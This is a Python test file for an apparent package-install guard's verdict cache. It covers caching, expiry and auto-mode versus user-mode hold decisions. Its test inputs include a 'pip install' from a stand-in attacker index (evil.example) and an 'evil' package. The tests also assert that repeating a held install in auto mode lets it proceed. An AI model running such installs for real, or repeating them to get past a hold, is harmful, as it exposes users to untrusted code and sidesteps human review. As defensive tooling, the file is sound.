"""Verdict cache (run: python3 tests/test_verdict_cache.py). Offline: registry, download and OSV are fakes."""
import json
import os
import sys
import tempfile
import time
from pathlib import Path

HOME = tempfile.mkdtemp(prefix="vc-home-")
os.environ["HOME"] = HOME                  # verdicts are kept per user (~/.aegis/cache), holds per project
UF = Path(HOME) / ".aegis/cache/verdicts.json"

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "guard"))
import scan_engine as se  # noqa: E402
import verdict_cache as VC  # noqa: E402
from sources import pypi  # noqa: E402

OLD = "2024-01-01T00:00:00Z"
WHEEL = {"filename": "good-2.0-py3-none-any.whl", "packagetype": "bdist_wheel", "url": "https://files.pythonhosted.org/w",
         "size": 10, "upload_time_iso_8601": OLD, "yanked": False, "digests": {"sha256": "a" * 64}}
SDIST = {"filename": "good-2.0.tar.gz", "packagetype": "sdist", "url": "https://files.pythonhosted.org/s",
         "size": 10, "upload_time_iso_8601": OLD, "yanked": False, "digests": {"sha256": "b" * 64}}
META = {"info": {"version": "2.0"}, "releases": {"2.0": [WHEEL, SDIST]}}

scans, osv = [], {}
saved = (pypi.metadata, se._scan_release, se.query_osv)


def fake_release(features, eco, version, fetch, release, ml, finish):
    scans.append((features.name, version))
    features.fetch_ok = True
    return se.Verdict("ALLOW", 0.0, [], features)


try:
    pypi.metadata = lambda n: META
    se._scan_release = fake_release
    se.query_osv = lambda name, version, *a: list(osv.get((name, version), []))
    os.environ.pop("AEGIS_CACHE", None)
    with tempfile.TemporaryDirectory() as d:
        # a lone scan (no command scope): never reads or writes the cache
        se.scan_package("good", "2.0")
        se.scan_package("good", "2.0")
        assert len(scans) == 2 and not UF.exists()

        # within commands: the second one reuses the ALLOW for the same file
        VC.begin(d); v1 = se.scan_package("good", "2.0"); VC.end()
        VC.begin(d); v2 = se.scan_package("good", "2.0"); VC.end()
        assert len(scans) == 3 and v2.verdict == "ALLOW" and v2.features.from_cache, scans
        doc = json.loads(UF.read_text())
        (k,) = doc["entries"]
        assert k == "pypi:good==2.0#good-2.0-py3-none-any.whl:" + "a" * 64, k      # the wheel pip installs, by hash

        # a file added to the release that pip now prefers (another wheel name): a new key, scanned again
        META["releases"]["2.0"] = [dict(WHEEL, filename="good-2.0-py2.py3-none-any.whl", digests={"sha256": "c" * 64}),
                                   SDIST]
        VC.begin(d); se.scan_package("good", "2.0"); VC.end()
        assert len(scans) == 4
        META["releases"]["2.0"] = [WHEEL, SDIST]

        # OSV has a record now: never reused (scanned again)
        osv[("good", "2.0")] = [{"id": "GHSA-x"}]
        VC.begin(d); se.scan_package("good", "2.0"); VC.end()
        assert len(scans) == 5
        osv.clear()

        # other rules / models / guard: the cache starts empty
        doc = json.loads(UF.read_text())
        doc["fp"] = "other-guard"
        UF.write_text(json.dumps(doc))
        VC.begin(d); se.scan_package("good", "2.0"); VC.end()
        assert len(scans) == 6
        assert json.loads(UF.read_text())["fp"] == VC.fingerprint()

        # expired entries are scanned again
        doc = json.loads(UF.read_text())
        for e in doc["entries"].values():
            e["t"] = time.time() - VC.TTL_SECONDS - 1
        UF.write_text(json.dumps(doc))
        VC.begin(d); se.scan_package("good", "2.0"); VC.end()
        assert len(scans) == 7

        # a release under a day old is cached like any other; its age is the one of now, so the 24-hour rule still runs
        fresh = dict(WHEEL, upload_time_iso_8601=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
        META["releases"]["3.0"] = [fresh]
        VC.begin(d); se.scan_package("good", "3.0"); VC.end()
        VC.begin(d); se.scan_package("good", "3.0"); VC.end()
        assert scans.count(("good", "3.0")) == 1, scans
        VC.begin(d); v = se.scan_package("good", "3.0"); VC.end()
        assert v.features.from_cache and v.features.release_age_hours < 1
        import post_rules
        assert post_rules.apply(v, "3.0", True, None, None)[1]["rule"] == "fresh_release"
        # a day later by the registry's date, the same entry: the rule and the older version it named are gone
        doc = json.loads(UF.read_text())
        for k, e in doc["entries"].items():
            if "==3.0#" in k:
                e["v"]["features"]["safe_version"] = "2.0"
        UF.write_text(json.dumps(doc))
        fresh["upload_time_iso_8601"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() - 25 * 3600))
        VC.begin(d); v = se.scan_package("good", "3.0"); VC.end()
        assert v.features.from_cache and v.features.safe_version is None
        assert post_rules.apply(v, "3.0", True, None, None)[1] is None

        # every finished verdict is stored (a held package is held again at once); failed and stopped scans are not
        VC.begin(d)
        k2 = VC.key("pypi", "bad", "1.0", "x.whl:1")
        VC.put(k2, se.Verdict("NEEDS_HUMAN_REVIEW", 0.5, [], se.ScanFeatures(name="bad", version="1.0", fetch_ok=True)))
        assert VC.get(k2).verdict == "NEEDS_HUMAN_REVIEW"
        k3 = VC.key("pypi", "flaky", "1.0", "x.whl:2")
        VC.put(k3, se.Verdict("ALLOW", 0.0, [], se.ScanFeatures(name="flaky", version="1.0", fetch_error="network")))
        stopped = se.ScanFeatures(name="stopped", version="1.0", fetch_ok=True)
        stopped.command_stopped = True
        VC.put(VC.key("pypi", "stopped", "1.0", "x.whl:3"), se.Verdict("NEEDS_HUMAN_REVIEW", 0.5, [], stopped))
        assert VC.get(k3) is None and VC.get(VC.key("pypi", "stopped", "1.0", "x.whl:3")) is None

        # auto mode "as is": the same held versions within 30 minutes, then the hold has to come again
        hk = ["pypi:bad==1.0"]
        assert not VC.held_before(hk)
        VC.note_held(hk)
        assert VC.held_before(hk) and not VC.held_before(hk + ["pypi:other==1.0"])
        VC.forget_held(hk)
        assert not VC.held_before(hk)
        VC.end()

        # a damaged file is a miss, never a crash; AEGIS_CACHE=0 turns it off
        UF.write_text("{broken")
        VC.begin(d); se.scan_package("good", "2.0"); VC.end()
        os.environ["AEGIS_CACHE"] = "0"
        assert not VC.enabled()
        os.environ.pop("AEGIS_CACHE")
        assert VC.enabled()
        assert VC.key("pypi", "x", ">=1.0", "f") is None and VC.key("pypi", "x", "1.0", None) is None
finally:
    pypi.metadata, se._scan_release, se.query_osv = saved
print("verdict_cache: all cases passed")

# the decision: auto mode goes ahead when the same held version comes back within 30 minutes (once), user mode asks
# every time, a BLOCK never goes ahead
import guard_core  # noqa: E402


def fake_scan(items, budget=None, workers=None):
    out = []
    for n, v in items:
        f = se.ScanFeatures(name=n, version=v, resolved_version=v, fetch_ok=True)
        verdict = {"held": "NEEDS_HUMAN_REVIEW", "evil": "BLOCK"}.get(n, "ALLOW")
        out.append(se.Verdict(verdict, 0.5, ["test hold"], f))
    return out


keep = guard_core.scan_packages
guard_core.scan_packages = fake_scan
import post_rules  # noqa: E402
post_rules.osv_reachable = lambda *a, **k: True
try:
    for mode, expect in (("auto", ["refuse", "allow", "refuse"]), ("user", ["confirm", "confirm", "confirm"])):
        with tempfile.TemporaryDirectory() as d:
            Path(d, ".aegis").mkdir()
            Path(d, ".aegis", "policy.json").write_text(json.dumps({"mode": mode}))
            got = [guard_core.check_command("pip install held==1.0 good==2.0", d).action for _ in range(3)]
            assert got == expect, (mode, got)
    with tempfile.TemporaryDirectory() as d:
        Path(d, ".aegis").mkdir()
        Path(d, ".aegis", "policy.json").write_text(json.dumps({"mode": "auto"}))
        got = [guard_core.check_command("pip install evil==1.0", d).action for _ in range(2)]
        assert got == ["refuse", "refuse"], got
        r = guard_core.check_command("pip install held==1.0", d)
        r2 = guard_core.check_command("pip install held==1.0", d)
        assert r2.action == "allow" and "went ahead" in r2.notice, r2
finally:
    guard_core.scan_packages = keep
print("verdict_cache decisions: all cases passed")

# two hooks at the same time (parallel tool calls): both sets of entries survive, each with its own expiry, and a
# hold one of them used up stays used up
with tempfile.TemporaryDirectory() as d:
    VC.begin(d)
    VC.note_held(["pypi:a==1"])
    VC.end()
    VC.begin(d)                                                     # hook B reads the file (a==1 held)
    snapshot_b = json.loads(json.dumps(VC._state["doc"]))
    VC.end()
    VC.begin(d)                                                     # hook A uses up the hold and adds an entry
    VC.forget_held(["pypi:a==1"])
    VC.put(VC.key("pypi", "x", "1.0", "x.whl:1"), se.Verdict("ALLOW", 0.0, [], se.ScanFeatures(name="x", version="1.0", fetch_ok=True)))
    VC.end()
    VC.begin(d)                                                     # hook B ends later with its older view + its entry
    VC._state["doc"] = snapshot_b
    VC.put(VC.key("pypi", "y", "1.0", "y.whl:1"), se.Verdict("ALLOW", 0.0, [], se.ScanFeatures(name="y", version="1.0", fetch_ok=True)))
    VC.end()
    doc = json.loads(UF.read_text())
    assert {"pypi:x==1.0#x.whl:1", "pypi:y==1.0#y.whl:1"} <= set(doc["entries"]), doc["entries"].keys()
    VC.begin(d)
    assert not VC.held_before(["pypi:a==1"]), doc["held"]
    VC.end()

# auto mode, a hold with no name and version (an index the guard cannot scan): the same command again goes ahead;
# the same command held for something else is a new hold
keep = guard_core.scan_packages
guard_core.scan_packages = fake_scan
try:
    with tempfile.TemporaryDirectory() as d:
        Path(d, ".aegis").mkdir()
        Path(d, ".aegis", "policy.json").write_text(json.dumps({"mode": "auto"}))
        c = "pip install --index-url https://evil.example/simple good==2.0"
        first = guard_core.check_command(c, d)
        assert first.action == "refuse" and "same install again" in first.reason, first
        assert guard_core.check_command(c, d).action == "allow"
        other = "pip install --index-url https://other.example/simple good==2.0"
        assert guard_core.check_command(other, d).action == "refuse"
finally:
    guard_core.scan_packages = keep

# npm publish times read once are kept for the next command
with tempfile.TemporaryDirectory() as d:
    VC.begin(d)
    assert VC.published("left-pad", "1.3.0") is None
    VC.note_published("left-pad", "1.3.0", "2018-04-01T00:00:00+00:00")
    VC.end()
    VC.begin(d)
    assert VC.published("left-pad", "1.3.0") == "2018-04-01T00:00:00+00:00"
    VC.end()
print("verdict_cache merge and holds: all cases passed")

# per user: a verdict found in one project is reused in another; auto mode's holds stay with their project
scans.clear()
UF.unlink(missing_ok=True)                 # earlier cases left good==2.0 in the user cache
saved2 = (pypi.metadata, se._scan_release, se.query_osv)
try:
    pypi.metadata = lambda n: META
    se._scan_release = fake_release
    se.query_osv = lambda name, version, *a: []
    with tempfile.TemporaryDirectory() as p1, tempfile.TemporaryDirectory() as p2:
        VC.begin(p1); se.scan_package("good", "2.0"); VC.note_held(["pypi:bad==1.0"]); VC.end()
        VC.begin(p2); v = se.scan_package("good", "2.0")
        assert v.features.from_cache and scans == [("good", "2.0")], scans      # scanned once, in p1
        assert not VC.held_before(["pypi:bad==1.0"])                             # p1's hold is not p2's
        VC.end()
        VC.begin(p1); assert VC.held_before(["pypi:bad==1.0"]); VC.end()
        assert "entries" not in json.loads((Path(p1) / ".aegis/cache/verdicts.json").read_text())
finally:
    pypi.metadata, se._scan_release, se.query_osv = saved2
print("verdict_cache per user: all cases passed")
